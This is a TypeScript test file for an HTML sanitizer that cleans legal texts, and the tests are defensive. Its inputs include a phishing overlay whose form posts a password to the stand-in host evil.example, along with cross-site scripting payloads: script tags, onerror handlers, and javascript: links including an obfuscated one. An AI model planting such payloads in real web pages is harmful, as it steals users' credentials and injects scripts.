// Copyright (c) 2024-2027 EVtivity. All rights reserved.
// SPDX-License-Identifier: BUSL-1.1

import { describe, it, expect } from 'vitest';
import {
  LEGAL_HTML_PURIFY_CONFIG,
  isAllowedLegalHref,
  sanitizeLegalHtml,
  sanitizeLegalTexts,
} from '../legal-html.js';

const PHISHING =
  '<div style="position:fixed;inset:0;z-index:9999;background:#fff">' +
  '<form action="https://evil.example/x" method="post">Session expired' +
  '<input name="password" type="password"><button>Sign in</button></form></div>' +
  '<style>body *{visibility:hidden}</style>';

describe('sanitizeLegalHtml', () => {
  it('drops forms, inputs, buttons, style elements and style attributes', () => {
    const out = sanitizeLegalHtml(PHISHING);
    expect(out).not.toMatch(/<form|<input|<button|<style|style=|action=|method=/i);
    expect(out).toBe('<div>Session expired</div>');
  });

  it('drops scripts, event handlers, embedded content and svg', () => {
    const out = sanitizeLegalHtml(
      '<p onclick="x()">A<script>alert(1)</script><img src=x onerror=alert(1)></p>' +
        '<iframe src="https://e.example"></iframe><object data="x"></object><embed src="y">' +
        '<svg><a href="javascript:alert(1)">s</a></svg>',
    );
    expect(out).toBe('<p>A</p>');
  });

  it('keeps text and structure tags and safe links', () => {
    const html =
      '<h2>Terms</h2><p><strong>Bold</strong> <em>it</em> <a href="https://e.example/a?b=1&amp;c=2">x</a> ' +
      '<a href="mailto:a@b.example">m</a></p><ul><li>one</li></ul>' +
      '<table><tbody><tr><td colspan="2">c</td></tr></tbody></table>';
    expect(sanitizeLegalHtml(html)).toBe(html);
  });

  it('keeps only http, https and mailto links, also with hidden schemes', () => {
    expect(sanitizeLegalHtml('<a href="javascript:alert(1)">x</a>')).toBe('<a>x</a>');
    expect(sanitizeLegalHtml('<a href="java&#x09;script:alert(1)">x</a>')).toBe('<a>x</a>');
    expect(sanitizeLegalHtml('<a href=" data:text/html,x">x</a>')).toBe('<a>x</a>');
    expect(sanitizeLegalHtml('<a href="/relative">x</a>')).toBe('<a>x</a>');
    expect(isAllowedLegalHref('HTTPS://e.example')).toBe(true);
    expect(isAllowedLegalHref('tel:123')).toBe(false);
  });

  it('drops hidden content and the contents of template, noscript, textarea and select', () => {
    const out = sanitizeLegalHtml(
      '<p>A<span style="display: none">hidden</span><span hidden>h2</span>' +
        '<span style="color:red;visibility:hidden">h3</span></p>' +
        '<template><p>t</p></template><noscript>n</noscript><textarea>ta</textarea>' +
        '<select><option>o</option></select><title>ti</title><p>B</p>',
    );
    expect(out).toBe('<p>A</p><p>B</p>');
  });

  it('escapes text so a parser difference cannot open a tag', () => {
    const out = sanitizeLegalHtml('<p title="a>b">x &lt;script&gt; "q"</p>');
    expect(out).toBe('<p>x &lt;script&gt; &quot;q&quot;</p>');
  });

  it('drops comments and unknown attributes and is idempotent', () => {
    const html = '<p class="c" id="i" data-x="1" aria-label="l"><!-- c -->x<br>y</p><hr>';
    const once = sanitizeLegalHtml(html);
    expect(once).toBe('<p>x<br>y</p><hr>');
    expect(sanitizeLegalHtml(once)).toBe(once);
    expect(sanitizeLegalHtml(PHISHING)).toBe(sanitizeLegalHtml(sanitizeLegalHtml(PHISHING)));
  });

  it('is idempotent when the element between two links is left out', () => {
    const link = '<a href="https://example.com">';
    const once = sanitizeLegalHtml(`${link}a<form>${link}b</a></form></a>`);
    expect(once).toBe(`${link}a</a>${link}b</a>`);
    expect(sanitizeLegalHtml(once)).toBe(once);
  });

  it('keeps numeric table and list attributes only where they belong', () => {
    expect(sanitizeLegalHtml('<ol start="3"><li>a</li></ol>')).toBe(
      '<ol start="3"><li>a</li></ol>',
    );
    expect(sanitizeLegalHtml('<p start="3" colspan="x">a</p>')).toBe('<p>a</p>');
  });
});

describe('sanitizeLegalTexts', () => {
  it('sanitizes every language and leaves out a text that becomes blank', () => {
    expect(sanitizeLegalTexts({ en: '<p>a</p><form>b</form>', de: '<script>x</script>' })).toEqual({
      en: '<p>a</p>b',
    });
  });
});

describe('LEGAL_HTML_PURIFY_CONFIG', () => {
  it('allows no form control, style or embedded element', () => {
    for (const tag of ['form', 'input', 'button', 'select', 'textarea', 'style', 'iframe', 'svg']) {
      expect(LEGAL_HTML_PURIFY_CONFIG.ALLOWED_TAGS).not.toContain(tag);
    }
    expect(LEGAL_HTML_PURIFY_CONFIG.ALLOWED_ATTR).not.toContain('style');
    expect(LEGAL_HTML_PURIFY_CONFIG.ALLOWED_URI_REGEXP.test('javascript:x')).toBe(false);
  });
});
